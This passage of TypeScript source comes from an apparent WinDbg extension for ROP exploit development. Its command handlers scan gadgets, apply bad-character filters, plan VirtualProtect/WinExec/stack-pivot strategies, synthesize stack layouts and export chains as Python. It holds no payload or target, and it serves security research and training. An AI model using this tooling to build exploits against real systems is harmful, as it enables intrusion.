          Rejected: (disc.stats.scanned - disc.stats.discovered).toString(),
        };
      }),
      {
        Section: "Corpus Summary",
        Module: uniqueModuleNames,
        "Raw Accepted": "",
        Rejected: "",
        "Semantic Gadgets": currentRopCorpus.gadgets.length.toString(),
        Capabilities: capRows.length.toString(),
      },
    ]);
  };

  const executeRopScanLive = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.scan_live");
    }
    const options = isPlainObject(args[0])
      ? args[0]
      : parseScanLivePositionalArgs(args);
    const requested = Array.isArray(options.modules)
      ? options.modules
      : Array.isArray(options.module)
        ? options.module
        : [options.module];
    const modules = requested
      .map((module) => module === undefined ? undefined : String(module).trim())
      .filter((module): module is string | undefined => module === undefined || module.length > 0);
    const parsedBadchars = parseHexByteList(options.badchars);
    return scanLiveCorpus(
      modules.length > 0 ? modules : [undefined],
      {
        badchars: Array.isArray(parsedBadchars) ? parsedBadchars : undefined,
        maxPerPattern: options.maxPerPattern as number | undefined,
        maxInstructionsPerGadget: options.maxInstructionsPerGadget as number | undefined,
        maxBackwardGadgets: options.maxBackwardGadgets as number | undefined,
      },
      Boolean(options.append),
    );
  };

  const executeRopScan = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.scan");
    }
    if (args.length === 0) {
      const rows = [{ Error: "rop.scan requires RP++ text input." }];
      setResult({
        command: "rop.scan",
        args: {},
        success: false,
        findings: [],
        warnings: [],
        errors: ["RP++ text input is required."],
      });
      return toDxResult("ROP Scan", rows);
    }

    if (args.length >= 1 && typeof args[0] === "string") {
      const scanBadchars = typeof args[1] === "string"
        ? parseHexByteList(args[1]) as number[] | undefined
        : undefined;
      return scanCorpus(args[0], {}, Array.isArray(scanBadchars) ? scanBadchars : undefined);
    }

    const options = isPlainObject(args[0]) ? args[0] : {};
    const text = (options.text ?? options.output ?? options.value ?? args[0]) as string | undefined;
    if (typeof text !== "string" || text.trim().length === 0) {
      const rows = [{ Error: "rop.scan requires a text property containing RP++ output." }];
      setResult({
        command: "rop.scan",
        args: options,
        success: false,
        findings: [],
        warnings: [],
        errors: ["RP++ text input is required."],
      });
      return toDxResult("ROP Scan", rows);
    }

    const parsedBadchars = parseHexByteList(options.badchars);
    return scanCorpus(text, {
      source: options.source as RPPlusProviderOptions["source"],
      provenance: options.provenance as RPPlusProviderOptions["provenance"],
      preserveEmptyLines: options.preserveEmptyLines as boolean | undefined,
    }, Array.isArray(parsedBadchars) ? parsedBadchars : undefined);
  };

  const executeCorpusExport = (...args: unknown[]): DxResult => {
    const path = typeof args[0] === "string" ? args[0] : undefined;
    if (!currentRopCorpus) {
      setResult({ command: "rop.corpus.export", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP Corpus Export", [{ Error: NO_ROP_CORPUS_MESSAGE }]);
    }
    const startedAt = Date.now();
    const text = exportCorpus(currentRopCorpus, fingerprintCorpus(currentRopCorpus));
    try {
      if (path) writeProofText(path, text);
    } catch (error) {
      const message = error instanceof Error ? error.message : String(error);
      setResult({ command: "rop.corpus.export", args: path ? { path } : {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Export", [{ Error: "Could not write '" + (path ?? "(console)") + "': " + message }]);
    }
    const elapsedSeconds = ((Date.now() - startedAt) / 1000).toFixed(1);
    const bytes = utf8ByteLength(text);
    const rows = [{
      Status: path ? "written" : "ready",
      File: path ?? "(console)",
      Gadgets: currentRopCorpus.gadgets.length.toString(),
      Bytes: bytes.toString(),
      Elapsed: `${elapsedSeconds}s`,
    }];
    if (path) out.info(`ROP corpus export complete in ${elapsedSeconds}s (${bytes} bytes).`);
    renderRows("ROP Corpus Export", rows);
    if (!path) out.print(text + "\n");
    setResult({ command: "rop.corpus.export", args: path ? { path } : {}, success: true, findings: rows, warnings: [], errors: [] });
    return toDxResult("ROP Corpus Export", rows);
  };

  const executeCorpusReport = (...args: unknown[]): DxResult => {
    const path = typeof args[0] === "string" ? args[0] : undefined;
    const index = currentRopCorpus ?? pendingImportedCorpus?.index;
    if (!index) {
      const message = "No ROP corpus is available. Run rop.scan(...) or rop.scan_live(...) first.";
      setResult({ command: "rop.corpus.report", args: {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Report", [{ Error: message }]);
    }
    const importedPending = currentRopCorpus === undefined && pendingImportedCorpus !== undefined;
    const modules = importedPending
      ? pendingImportedCorpus!.fingerprint.modules.map((module) => ({ name: module.name, base: BigInt(module.base), aslr: "unknown" as const }))
      : corpusReportModules();
    const text = formatCorpusReport(index, {
      pointerSize: getPointerSize(),
      origin: importedPending ? "imported" : corpusOrigin,
      validation: importedPending ? "unverified" : corpusValidation,
      modules,
      badchars: importedPending ? undefined : corpusBadchars,
    });
    try {
      if (path) writeProofText(path, text);
    } catch (error) {
      const message = error instanceof Error ? error.message : String(error);
      setResult({ command: "rop.corpus.report", args: path ? { path } : {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Report", [{ Error: "Could not write '" + path + "': " + message }]);
    }
    // WinDbg can coalesce the last line of one multiline debugLog call with
    // the DxResult that follows. Emit each report line independently, then a
    // blank line, so the final gadget row is complete before dx renders.
    if (!path) {
      for (const line of text.split("\n")) out.print(line);
      out.print("");
    }
    const rows = [{ Status: path ? "written" : "printed", File: path ?? "(console)", Gadgets: index.gadgets.length.toString() }];
    if (path) renderRows("ROP Corpus Report", rows);
    setResult({
      command: "rop.corpus.report",
      args: path ? { path } : {},
      success: true,
      findings: rows,
      warnings: importedPending ? ["Imported corpus addresses are unverified."] : [],
      errors: [],
    });
    return toDxResult("ROP Corpus Report", rows);
  };

  const executeCorpusImport = (...args: unknown[]): DxResult => {
    const path = typeof args[0] === "string" ? args[0] : undefined;
    if (!path) {
      const message = "rop.corpus.import requires a JSON file path.";
      setResult({ command: "rop.corpus.import", args: {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Import", [{ Error: message }]);
    }
    try {
      pendingImportedCorpus = importCorpus(readText(path));
      currentRopCorpus = undefined;
      corpusOrigin = "imported";
      corpusValidation = "unverified";
      corpusBadchars = undefined;
      invalidateCorpusPlans();
      resetCorpusModules();
      const rows = [{ Status: "stale-imported", File: path, Gadgets: pendingImportedCorpus.index.gadgets.length.toString() }];
      renderRows("ROP Corpus Import", rows);
      setResult({ command: "rop.corpus.import", args: { path }, success: true, findings: rows, warnings: ["Imported corpus is inactive until validation succeeds."], errors: [] });
      return toDxResult("ROP Corpus Import", rows);
    } catch (error) {
      const message = error instanceof Error ? error.message : String(error);
      setResult({ command: "rop.corpus.import", args: { path }, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Import", [{ Error: message }]);
    }
  };

  const executeCorpusValidate = (): DxResult => {
    if (!pendingImportedCorpus) {
      const message = "No imported ROP corpus is awaiting validation.";
      setResult({ command: "rop.corpus.validate", args: {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("ROP Corpus Validate", [{ Error: message }]);
    }
    const result = validateCorpus(pendingImportedCorpus, fingerprintCorpus(pendingImportedCorpus.index));
    if (!result.valid) {
      const rows = [{ Status: "stale", Detail: result.reasons.join("; ") }];
      renderRows("ROP Corpus Validate", rows);
      setResult({ command: "rop.corpus.validate", args: {}, success: false, findings: [], warnings: [], errors: result.reasons });
      return toDxResult("ROP Corpus Validate", rows);
    }
    currentRopCorpus = pendingImportedCorpus.index;
    pendingImportedCorpus = undefined;
    corpusOrigin = "imported";
    corpusValidation = "sampled";
    corpusBadchars = undefined;
    invalidateCorpusPlans();
    const rows = [{ Status: "validated", Detail: "module mappings and sampled gadget bytes match" }];
    renderRows("ROP Corpus Validate", rows);
    setResult({ command: "rop.corpus.validate", args: {}, success: true, findings: rows, warnings: [], errors: [] });
    return toDxResult("ROP Corpus Validate", rows);
  };

  const executeCorpusLookup = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.corpus.lookup");
    const address = Number(args[0]);
    if (!Number.isFinite(address)) {
      const rows = [{ Status: "ERROR", Detail: "rop.corpus.lookup requires a numeric gadget address." }];
      renderRows("ROP Corpus Lookup", rows);
      return toDxResult("ROP Corpus Lookup", rows);
    }
    if (!currentRopCorpus) {
      const rows = [{ Status: "ERROR", Detail: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Corpus Lookup", rows);
      return toDxResult("ROP Corpus Lookup", rows);
    }
    warnIfCorpusStale();
    const matches = currentRopCorpus.gadgets.filter((gadget) => gadget.locations.some((location) => location.virtualAddress === (address >>> 0)));
    if (matches.length === 0) {
      const rows = [{ Status: "NOT_FOUND", Address: hex32(BigInt(address)), Detail: "Address is not in the active corpus; lookup does not scan memory." }];
      renderRows("ROP Corpus Lookup", rows);
      return toDxResult("ROP Corpus Lookup", rows);
    }
    const rows = matches.map((gadget) => ({
      Status: "FOUND", Address: hex32(BigInt(address)), Sequence: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
      StackDelta: formatSemanticField(gadget.semanticSummary.summary.stackDelta),
      Reads: formatSemanticField(gadget.semanticSummary.summary.reads), Writes: formatSemanticField(gadget.semanticSummary.summary.writes),
      Capabilities: gadget.capabilities.map((capability) => capability.kind).join(", "),
      Locations: gadget.locations.map((location) => location.module ?? "unknown").join(", "), Validation: corpusValidation,
    }));
    renderRows("ROP Corpus Lookup", rows);
    setResult({ command: "rop.corpus.lookup", args: { address }, success: true, findings: matches, warnings: [], errors: [] });
    return toDxResult("ROP Corpus Lookup", rows);
  };

  // ── rop.gadget_info ──────────────────────────────────────────────────
  const executeRopGadgetInfo = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.gadget_info");

    // Support {step: N} to inspect a chain step
    const opts = isPlainObject(args[0]) ? args[0] : {};
    if ("step" in opts && opts.step !== undefined) {
      const stepIndex = Number(opts.step);
      const chainSource = lastResult?.command === "rop.generate" || lastResult?.command === "rop.chain_edit"
        ? (lastResult.findings[0] as Record<string, unknown> | undefined)?.chain as { steps: import("./rop/chain").ChainStep[] } | undefined
        : undefined;
      if (!chainSource?.steps || chainSource.steps.length === 0) {
        const rows = [{ Status: "ERROR", Detail: "No chain available. Run rop.generate first." }];
        renderRows("ROP Gadget Info", rows);
        return toDxResult("ROP Gadget Info", rows);
      }
      if (stepIndex < 0 || stepIndex >= chainSource.steps.length) {
        const rows = [{ Status: "ERROR", Detail: `Step ${stepIndex} out of range (0..${chainSource.steps.length - 1}).` }];
        renderRows("ROP Gadget Info", rows);
        return toDxResult("ROP Gadget Info", rows);
      }
      const step = chainSource.steps[stepIndex];
      if (step.kind === "gadget" && step.address !== undefined) {
        return executeRopGadgetInfo(Number(step.address));
      }
      // Value/filler/placeholder step
      const badchars = corpusBadchars ?? [];
      const hexVal = step.value !== undefined ? hex32(BigInt(step.value >>> 0)) : step.placeholder ?? "????????";
      const comment = (step.comment ?? "").toLowerCase();
      let role = "value";
      if (comment.includes("junk") || comment.includes("side effect")) role = "filler";
      else if (comment.includes("padding") || comment.includes("ret ")) role = "retN pad";
      else if (step.placeholder) role = "placeholder";
      let safe = "—";
      if (badchars.length > 0 && step.value !== undefined && !step.placeholder) {
        safe = dwordIsByteSafe(BigInt(step.value >>> 0), badchars) ? "ok" : "BAD";
      }
      const rows = [
        { Field: "Step", Value: String(stepIndex), Detail: `of ${chainSource.steps.length}` },
        { Field: "Kind", Value: step.kind, Detail: role },
        { Field: "Hex", Value: hexVal, Detail: "" },
        { Field: "Comment", Value: step.comment, Detail: "" },
        { Field: "BadcharSafe", Value: safe, Detail: badchars.length > 0 ? `${badchars.length} badchars active` : "no badchars set" },
      ];
      renderRows("ROP Step Info", rows);
      setResult({ command: "rop.gadget_info", args: { step: stepIndex }, success: true, findings: [{ step, role }], warnings: [], errors: [] });
      return toDxResult("ROP Step Info", rows);
    }

    const address = Number(args[0]);
    if (!Number.isFinite(address)) {
      const rows = [{ Status: "ERROR", Detail: "rop.gadget_info requires a numeric address or {step: N}." }];
      renderRows("ROP Gadget Info", rows);
      return toDxResult("ROP Gadget Info", rows);
    }
    if (!currentRopCorpus) {
      const rows = [{ Status: "ERROR", Detail: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Gadget Info", rows);
      return toDxResult("ROP Gadget Info", rows);
    }
    warnIfCorpusStale();
    const gadget = currentRopCorpus.gadgets.find((g) => g.locations.some((loc) => loc.virtualAddress === (address >>> 0)));
    if (!gadget) {
      const rows = [{ Status: "NOT_FOUND", Address: hex32(BigInt(address)), Detail: "Address is not in the active corpus." }];
      renderRows("ROP Gadget Info", rows);
      return toDxResult("ROP Gadget Info", rows);
    }

    const effects = gadgetEffects(gadget);
    const retN = retImmBytes(gadget);
    const summary = gadget.semanticSummary.summary;
    const badchars = corpusBadchars ?? [];
    const addrBigInt = BigInt(address >>> 0);
    const addrSafe = badchars.length > 0 ? dwordIsByteSafe(addrBigInt, badchars) : true;

    const rows: Array<Record<string, string>> = [];

    // Basic info
    const loc = gadget.locations.find((l) => l.virtualAddress === (address >>> 0));
    rows.push({
      Field: "Address",
      Value: hex32(addrBigInt),
      Detail: loc?.module ?? "",
    });
    rows.push({
      Field: "Sequence",
      Value: gadget.instructions.map((i) => i.normalizedText || i.originalText).join(" ; "),
      Detail: `${gadget.instructions.length} instruction${gadget.instructions.length === 1 ? "" : "s"}`,
    });

    // Capabilities
    for (const cap of gadget.capabilities) {
      const parts: string[] = [cap.kind];
      if ("register" in cap && typeof cap.register === "string") parts.push(`reg=${cap.register}`);
      if ("source" in cap && typeof cap.source === "string") parts.push(`src=${cap.source}`);
      if ("destination" in cap && typeof cap.destination === "string") parts.push(`dst=${cap.destination}`);
      rows.push({ Field: "Capability", Value: parts[0], Detail: parts.slice(1).join(", ") });
    }

    // Stack delta
    rows.push({ Field: "StackDelta", Value: gadgetStackDisplay(gadget), Detail: formatSemanticField(summary.stackDelta) });

    // RetN
    rows.push({ Field: "RetN", Value: retN < 0 ? "not ret-terminated" : retN === 0 ? "clean (ret)" : `${retN} bytes (ret 0x${retN.toString(16)})`, Detail: "" });

    // Side effects
    rows.push({ Field: "Clobbers", Value: effects.clobbers.length > 0 ? effects.clobbers.join(", ") : "none", Detail: "" });
    rows.push({ Field: "Safe", Value: effects.safe ? "yes" : "no", Detail: effects.reason ?? "" });
    rows.push({ Field: "Fillers", Value: effects.fillers.length > 0 ? `${effects.fillers.length} slot${effects.fillers.length === 1 ? "" : "s"}` : "none", Detail: effects.fillers.map((f) => f.comment).join("; ") });

    // Memory access
    rows.push({ Field: "MemReads", Value: formatSemanticField(summary.reads), Detail: "" });
    rows.push({ Field: "MemWrites", Value: formatSemanticField(summary.writes), Detail: "" });

    // Categories
    if (gadget.categories.length > 0) {
      rows.push({ Field: "Categories", Value: gadget.categories.join(", "), Detail: "" });
    }

    // Register transforms from semanticSummary
    const transforms = summary.registerTransforms;
    if (transforms) {
      for (const [reg, expr] of Object.entries(transforms)) {
        if (expr.kind === "unknown") continue;
        let desc: string;
        if (expr.kind === "constant") desc = `0x${(expr.value >>> 0).toString(16)}`;
        else if (expr.kind === "affine") desc = expr.base === "none" ? `${expr.offset}` : expr.offset ? `${expr.base} + ${expr.offset}` : `${expr.base}`;
        else if (expr.kind === "memory") desc = `[mem]`;
        else desc = "?";
        rows.push({ Field: "Transform", Value: `${reg} ← ${desc}`, Detail: expr.kind });
      }
    }

    // Badchar safety
    rows.push({ Field: "AddrBadcharSafe", Value: addrSafe ? "yes" : "NO — address contains badchar bytes", Detail: badchars.length > 0 ? `badchars: ${badchars.map((b) => `0x${b.toString(16).padStart(2, "0")}`).join(", ")}` : "no badchars set" });

    // All locations
    if (gadget.locations.length > 1) {
      for (const l of gadget.locations) {
        rows.push({ Field: "Location", Value: hex32(BigInt(l.virtualAddress ?? 0)), Detail: l.module ?? "unknown" });
      }
    }

    renderRows("ROP Gadget Info", rows);
    setResult({ command: "rop.gadget_info", args: { address }, success: true, findings: [{ gadget, effects, retN, addrSafe }], warnings: [], errors: [] });
    return toDxResult("ROP Gadget Info", rows);
  };

  const executeRopQuery = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.query");
    }
    let query: RopQuery | undefined;
    let verbose = false;
    let fieldError: string | undefined;
    const listFields: Array<keyof RopQuery> = [
      "reads",
      "writes",
      "preserves",
      "preservesThroughout",
      "capability",
      "terminator",
    ];
    const scalarFields: Array<keyof RopQuery> = [
      "stackDelta",
      "memoryReads",
      "memoryWrites",
      "memoryRead",
      "memoryWrite",
      "executableOnly",
    ];
    // Common singular/short forms mapped to the canonical field name.
    const fieldAliases: Record<string, keyof RopQuery> = {
      write: "writes",
      read: "reads",
      preserve: "preserves",
      preservethroughout: "preservesThroughout",
      cap: "capability",
      capabilities: "capability",
      term: "terminator",
      stackdelta: "stackDelta",
      memorywrite: "memoryWrite",
      memoryread: "memoryRead",
    };
    if (isPlainObject(args[0])) {
      const { verbose: requestedVerbose, ...queryFields } = args[0];
      verbose = requestedVerbose === true;
      query = queryFields as RopQuery;
    } else if (typeof args[0] === "string" && args[1] !== undefined) {
      const raw = args[0].trim();
      const field = (fieldAliases[raw.toLowerCase()] ?? raw) as keyof RopQuery;
      if (listFields.includes(field)) {
        query = { [field]: [args[1]] } as RopQuery;
      } else if (scalarFields.includes(field)) {
        query = { [field]: args[1] } as RopQuery;
      } else {
        fieldError = `Unsupported field '${raw}'. Supported: ${[...listFields, ...scalarFields].join(", ")}.`;
      }
      if (query && args[2] !== undefined) {
        query.executableOnly = Boolean(args[2]);
      }
      verbose = args[3] === true;
    }
    if (!query) {
      const message = fieldError ?? "rop.query requires a supported field and value. Supported: " + [...listFields, ...scalarFields].join(", ") + ".";
      const rows = [{ Error: message }];
      renderRows("ROP Query", rows);
      setResult({
        command: "rop.query",
        args: {},
        success: false,
        findings: [],
        warnings: [],
        errors: [message],
      });
      return toDxResult("ROP Query", rows);
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Query", rows);
      setResult({
        command: "rop.query",
        args: query as Record<string, unknown>,
        success: false,
        findings: [],
        warnings: [],
        errors: [NO_ROP_CORPUS_MESSAGE],
      });
      return toDxResult("ROP Query", rows);
    }
    const queryStale = staleCorpusGuard("ROP Query", "rop.query");
    if (queryStale) return queryStale;

    const gadgets = currentRopCorpus.query(query);
    const rows = queryRows(query, verbose);
    renderRows("ROP Query", rows);
    setResult({
      command: "rop.query",
      args: { ...query as Record<string, unknown>, verbose },
      success: true,
      findings: gadgets,
      warnings: [],
      errors: [],
    });
    return toDxResult("ROP Query", rows);
  };

  const executeRopCapabilities = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.capabilities");
    }
    if (currentRopCorpus) warnIfCorpusStale();
    const rows = capabilityRows();
    renderRows("ROP Capabilities", rows);
    setResult({
      command: "rop.capabilities",
      args: {},
      success: currentRopCorpus !== undefined,
      findings: currentRopCorpus ? currentRopCorpus.gadgets : [],
      warnings: [],
      errors: currentRopCorpus ? [] : [NO_ROP_CORPUS_MESSAGE],
    });
    return toDxResult("ROP Capabilities", rows);
  };

  const executeRopPlan = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.plan");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Plan", rows);
      return toDxResult("ROP Plan", rows);
    }
    const options = isPlainObject(args[0])
      ? args[0]
      : { strategy: args[0], apiResolution: args[1] };
    const strategy = normalizeExploitStrategy(String(options.strategy ?? ""));
    if (!strategy) {
      const rows = [{ Error: "Unsupported strategy. Use VirtualProtect, VirtualAlloc, WriteProcessMemory, VirtualProtectEx, VirtualAllocEx, WinExec, or Stack Pivot." }];
      renderRows("ROP Plan", rows);
      return toDxResult("ROP Plan", rows);
    }
    const resolution = String(options.apiResolution ?? options.resolution ?? "direct").toLowerCase();
    if (resolution !== "direct" && resolution !== "iat") {
      const rows = [{ Error: "API resolution must be direct or iat." }];
      renderRows("ROP Plan", rows);
      return toDxResult("ROP Plan", rows);
    }
    const plan = planExploitStrategy(currentRopCorpus, {
      strategy,
      apiResolution: resolution as ApiResolutionMode,
    }, nextRopPlanId++);
    ropPlans.set(plan.id, { plan, generation: corpusGeneration });
    const rows = strategyPlanRows(plan);
    renderRows(`ROP Plan ${plan.id}: ${plan.strategy}`, rows);
    setResult({
      command: "rop.plan",
      args: options,
      success: plan.strategies.some((candidate) => candidate.possible),
      findings: [plan],
      warnings: [],
      errors: [],
    });
    return toDxResult(`ROP Plan ${plan.id}`, rows);
  };

  const executeRopEmit = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.emit");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Emit", rows);
      return toDxResult("ROP Emit", rows);
    }
    const emitStale = staleCorpusGuard("ROP Emit", "rop.emit");
    if (emitStale) return emitStale;
    const options = isPlainObject(args[0])
      ? args[0]
      : { planId: args[0], strategyId: args[1] };
    const planId = Number(options.planId ?? options.plan_id);
    const strategyId = options.strategyId ?? options.strategy_id;
    const entry = ropPlans.get(planId);
    if (!entry) {
      const rows = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
      renderRows("ROP Emit", rows);
      return toDxResult("ROP Emit", rows);
    }
    if (entry.generation !== corpusGeneration) {
      const rows = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
      renderRows("ROP Emit", rows);
      return toDxResult("ROP Emit", rows);
    }
    const result = ropEmitter.emit(
      currentRopCorpus,
      entry.plan,
      strategyId === undefined ? undefined : Number(strategyId),
    );
    const rows = emissionRows(result);
    renderRows(`ROP Emit ${entry.plan.id}.${result.strategyId}`, rows);
    setResult({
      command: "rop.emit",
      args: options,
      success: result.success,
      findings: [result],
      warnings: [],
      errors: result.success ? [] : result.diagnostics,
    });
    return toDxResult(`ROP Emit ${entry.plan.id}.${result.strategyId}`, rows);
  };

  const executeRopSynthesize = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.synthesize");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Synthesize", rows);
      return toDxResult("ROP Synthesize", rows);
    }
    const synthStale = staleCorpusGuard("ROP Synthesize", "rop.synthesize");
    if (synthStale) return synthStale;
    const options = isPlainObject(args[0])
      ? args[0]
      : { planId: args[0], ...(isPlainObject(args[1]) ? args[1] as Record<string, unknown> : {}) };
    const planId = Number(options.planId ?? options.plan_id ?? args[0]);
    const entry = ropPlans.get(planId);
    if (!entry) {
      const rows = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
      renderRows("ROP Synthesize", rows);
      return toDxResult("ROP Synthesize", rows);
    }
    if (entry.generation !== corpusGeneration) {
      const rows = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
      renderRows("ROP Synthesize", rows);
      return toDxResult("ROP Synthesize", rows);
    }

    let state = cachedExploitState;
    if (!state) {
      const rows = [{ Error: NO_EXPLOIT_STATE_MESSAGE }];
      renderRows("ROP Synthesize", rows);
      return toDxResult("ROP Synthesize", rows);
    }

    const overrides = isPlainObject(args[1]) ? args[1] as Record<string, unknown> : {};
    if (Object.keys(overrides).length > 0) {
      state = mergeExploitStateOverrides(state, overrides);
    }

    const result = synthesize(currentRopCorpus, entry.plan, state);
    const title = `ROP Synthesize ${planId}`;

    out.section(title);
    out.info(`Path: ${result.entryPath}`);
    out.info(`Status: ${result.status}`);
    out.info(`Layout: ${result.layoutProduced ? "produced" : "none"}`);
    out.info(`Constraint compatible: ${result.constraintCompatible ? "yes" : "no"}`);

    if (result.layoutProduced) {
      out.info(`Strategy: ${result.strategy} / ${result.shape}`);
      out.info(`Total: ${result.totalBytes} bytes`);
      if (result.placeholders.length > 0) {
        out.info(`Resolve before use: ${result.placeholders.join(", ")}`);
      }
      if (result.pivot) {
        out.info(`Pivot: ${result.pivot.sequence} (source: ${result.pivot.source}${result.pivot.sourceRegister ? ` ${result.pivot.sourceRegister}` : ""})`);
      }
    }

    for (const v of result.violations) {
      out.warn(`VIOLATION: ${v.message}`);
    }
    for (const b of result.blockers) {
      out.error(`BLOCKER: ${b.message}`);
    }
    for (const w of result.warnings) {
      out.warn(w.message);
    }

    if (!result.constraintCompatible && result.layoutProduced && result.violations.length > 0) {
      out.info("Operator action: synthesize values arithmetically, use writable memory construction, or select an alternate strategy.");
    }

    const rows = synthesisRows(result);
    renderRows(title, rows);
    setResult({
      command: "rop.synthesize",
      args: options,
      success: result.status === "complete",
      findings: [result],
      warnings: [
        ...result.violations.map((v) => v.message),
        ...result.warnings.map((w) => w.message),
      ],
      errors: result.blockers.map((b) => b.message),
    });
    return toDxResult(title, rows);
  };

  const executeRopExport = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.export");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Export", rows);
      return toDxResult("ROP Export", rows);
    }
    const exportStale = staleCorpusGuard("ROP Export", "rop.export");
    if (exportStale) return exportStale;
    const options = isPlainObject(args[0])
      ? args[0]
      : { planId: args[0], path: args[1] };
    const planId = Number(options.planId ?? options.plan_id ?? args[0]);
    const filePath = options.path ?? options.file ?? (typeof args[1] === "string" ? args[1] : undefined);
    const entry = ropPlans.get(planId);
    if (!entry) {
      const rows = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
      renderRows("ROP Export", rows);
      return toDxResult("ROP Export", rows);
    }
    if (entry.generation !== corpusGeneration) {
      const rows = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
      renderRows("ROP Export", rows);
      return toDxResult("ROP Export", rows);
    }

    const emitResult: EmissionResult = ropEmitter.emit(currentRopCorpus, entry.plan);
    if (!emitResult.success) {
      const rows = [{ Error: `Emit failed for plan ${planId}: ${emitResult.diagnostics.join("; ")}` }];
      renderRows("ROP Export", rows);
      return toDxResult("ROP Export", rows);
    }

    const exportEmit: ExportableEmission = {
      planId: emitResult.planId,
      strategy: emitResult.strategy,
      shape: emitResult.shape,
      gadgets: emitResult.gadgets.map((g) => ({
        capability: g.capability,
        address: g.address,
        module: g.module,
        sequence: g.sequence,
      })),
    };

    let exportSynth: ExportableSynthesis | undefined;
    if (cachedExploitState) {
      const synthResult: SynthesisResult = synthesize(currentRopCorpus, entry.plan, cachedExploitState);
      if (synthResult.layoutProduced) {
        exportSynth = {
          planId: synthResult.planId,
          strategy: synthResult.strategy,
          shape: synthResult.shape,
          entryPath: synthResult.entryPath,
          status: synthResult.status,
          slots: synthResult.slots,
          placeholders: synthResult.placeholders,
          violations: synthResult.violations.map((v) => v.message),
        };
      }
    }

    const pythonLines = formatExportPython(exportEmit, exportSynth);
    const title = `ROP Export ${planId}`;

    if (typeof filePath === "string" && filePath.length > 0) {
      const hostAny = host as unknown as {
        namespace?: { Debugger?: { Utility?: { Control?: { ExecuteCommand?: (cmd: string) => unknown } } } };
      };
      const exec = hostAny.namespace?.Debugger?.Utility?.Control?.ExecuteCommand;
      if (typeof exec === "function") {
        exec(`.logopen /u "${filePath}"`);
        for (const line of pythonLines) {
          host.diagnostics.debugLog(`${line}\n`);
        }
        exec(".logclose");
        out.section(title);
        out.info(`Written to ${filePath}`);
        out.info(`${pythonLines.length} lines, ${exportEmit.gadgets.length} gadgets`);
        if (exportSynth) {
          out.info(`Includes stack layout (${exportSynth.slots.length} slots, ${exportSynth.entryPath})`);
        }
      } else {
        out.section(title);
        out.warn("File write unavailable (not running in WinDbg). Printing to console instead.");
        for (const line of pythonLines) {
          out.print(line);
        }
      }
    } else {
      out.section(title);
      for (const line of pythonLines) {
        out.print(line);
      }
    }

    const rows = [
      {
        Plan: planId.toString(),
        Strategy: `${exportEmit.strategy} / ${exportEmit.shape}`,
        Gadgets: exportEmit.gadgets.length.toString(),
        Layout: exportSynth ? `${exportSynth.slots.length} slots` : "no exploit state",
        File: typeof filePath === "string" ? filePath : "(console)",
      },
    ];
    renderRows(title, rows);
    setResult({
      command: "rop.export",
      args: options,
      success: true,
      findings: [{ python: pythonLines, emit: exportEmit, synthesis: exportSynth }],
      warnings: [],
      errors: [],
    });
    return toDxResult(title, rows);
  };

  const formatExploitStateRows = (state: ExploitState): Array<Record<string, string>> => {
    const rows: Array<Record<string, string>> = [];
    rows.push({ Section: "Control", Field: "mechanism", Value: state.control.mechanism });
    rows.push({ Section: "Control", Field: "eipControlled", Value: String(state.control.instructionPointerControlled) });
    if (state.stack.espAtControl !== undefined) {
      rows.push({ Section: "Stack", Field: "espAtControl", Value: `0x${(state.stack.espAtControl >>> 0).toString(16).toUpperCase().padStart(8, "0")}` });
    }
    rows.push({ Section: "Stack", Field: "controlledBeforeEsp", Value: state.stack.controlledBeforeEsp.toString() });
    rows.push({ Section: "Stack", Field: "controlledAfterEsp", Value: state.stack.controlledAfterEsp.toString() });
    rows.push({ Section: "Stack", Field: "contiguousControlledBytes", Value: state.stack.contiguousControlledBytes.toString() });
    rows.push({ Section: "Stack", Field: "readable", Value: String(state.stack.readable) });
